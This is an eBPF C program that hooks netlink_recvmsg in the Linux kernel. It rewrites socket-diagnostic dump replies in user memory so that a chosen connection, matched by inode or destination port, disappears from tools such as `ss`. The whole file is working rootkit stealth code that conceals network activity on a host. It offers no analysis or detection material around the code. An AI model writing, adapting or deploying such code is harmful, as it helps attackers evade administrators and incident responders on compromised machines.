// SPDX-License-Identifier: GPL-2.0
//
// Hide one connection record from a NETLINK_SOCK_DIAG dump (what `ss` reads)
// by adding the hidden record's aligned nlmsg_len to the previous record's
// nlmsg_len, so NLMSG_NEXT jumps over it while NLMSG_OK still passes.
//
// Build: clang -O2 -g -target bpf -D__TARGET_ARCH_x86 -c sock_diag.bpf.c -o sock_diag.bpf.o
#include <linux/bpf.h>
#include <linux/types.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>

#define MAX_MSGS 512
#define SOCK_DIAG_BY_FAMILY 20

struct nlmsghdr {
    __u32 nlmsg_len;
    __u16 nlmsg_type;
    __u16 nlmsg_flags;
    __u32 nlmsg_seq;
    __u32 nlmsg_pid;
};

struct iovec_partial {
    void *iov_base;
    __u64 iov_len;
};

struct recv_args {
    __u64 base;
    __u64 len;
};

/* key 0: inode == 0 && dport == 0 disables the hook. dport is network byte order. */
struct target {
    __u32 inode;
    __u32 dport;
};

struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, __u32);
    __type(value, struct recv_args);
} recv_args_map SEC(".maps");

struct {
    __uint(type, BPF_MAP_TYPE_ARRAY);
    __uint(max_entries, 1);
    __type(key, __u32);
    __type(value, struct target);
} target SEC(".maps");

SEC("kprobe/netlink_recvmsg")
int handle_recvmsg_entry(struct pt_regs *ctx)
{
    __u32 pid = (__u32)(bpf_get_current_pid_tgid() >> 32);
    __u64 msg = (__u64)PT_REGS_PARM2(ctx);
    __u64 iov_ptr = 0;

    /* struct msghdr: msg_iov lives at offset 16 on x86_64. */
    bpf_probe_read_kernel(&iov_ptr, sizeof(iov_ptr), (void *)(msg + 16));
    if (!iov_ptr)
        return 0;
    struct iovec_partial iov = {};
    bpf_probe_read_kernel(&iov, sizeof(iov), (void *)iov_ptr);

    struct recv_args a = { .base = (__u64)iov.iov_base, .len = (__u64)iov.iov_len };
    bpf_map_update_elem(&recv_args_map, &pid, &a, BPF_ANY);
    return 0;
}

SEC("kretprobe/netlink_recvmsg")
int handle_recvmsg_exit(struct pt_regs *ctx)
{
    __u32 pid = (__u32)(bpf_get_current_pid_tgid() >> 32);
    struct recv_args *a = bpf_map_lookup_elem(&recv_args_map, &pid);
    if (!a)
        return 0;
    __u64 base = a->base;
    __s64 ret = PT_REGS_RC(ctx);
    bpf_map_delete_elem(&recv_args_map, &pid);
    if (ret <= (__s64)sizeof(struct nlmsghdr))
        return 0;

    __u32 zero = 0;
    struct target *t = bpf_map_lookup_elem(&target, &zero);
    if (!t || (t->inode == 0 && t->dport == 0))
        return 0;

    __u64 prev_off = 0;
    __u32 prev_len = 0;
    int have_prev = 0;
    __u64 off = 0;

    for (int i = 0; i < MAX_MSGS; i++) {
        if (off + sizeof(struct nlmsghdr) > (__u64)ret)
            break;
        struct nlmsghdr hdr = {};
        if (bpf_probe_read_user(&hdr, sizeof(hdr), (void *)(base + off)) < 0)
            break;
        if (hdr.nlmsg_len < sizeof(struct nlmsghdr))
            break;
        if (off + hdr.nlmsg_len > (__u64)ret)
            break;

        int match = 0;
        if (hdr.nlmsg_type == SOCK_DIAG_BY_FAMILY) {
            /* inet_diag_msg.id.idiag_inode is at payload offset 68 -> msg offset 84. */
            if (t->inode) {
                __u32 inode = 0;
                if (bpf_probe_read_user(&inode, sizeof(inode), (void *)(base + off + 84)) == 0 &&
                    inode == t->inode)
                    match = 1;
            }
            /* inet_diag_msg.id.idiag_dport is at payload offset 6 -> msg offset 22. */
            if (t->dport) {
                __u16 dport = 0;
                if (bpf_probe_read_user(&dport, sizeof(dport), (void *)(base + off + 22)) == 0 &&
                    dport == (__u16)t->dport)
                    match = 1;
            }
        }

        __u32 aligned = (hdr.nlmsg_len + 3) & ~3u;
        if (match) {
            if (have_prev) {
                __u32 merged = prev_len + aligned;
                bpf_probe_write_user((void *)(base + prev_off), &merged, sizeof(merged));
                prev_len = merged;
            }
            /* First record in the dump: no previous record to grow. */
        } else {
            prev_off = off;
            prev_len = hdr.nlmsg_len;
            have_prev = 1;
        }
        off += aligned;
    }
    return 0;
}

char LICENSE[] SEC("license") = "GPL";
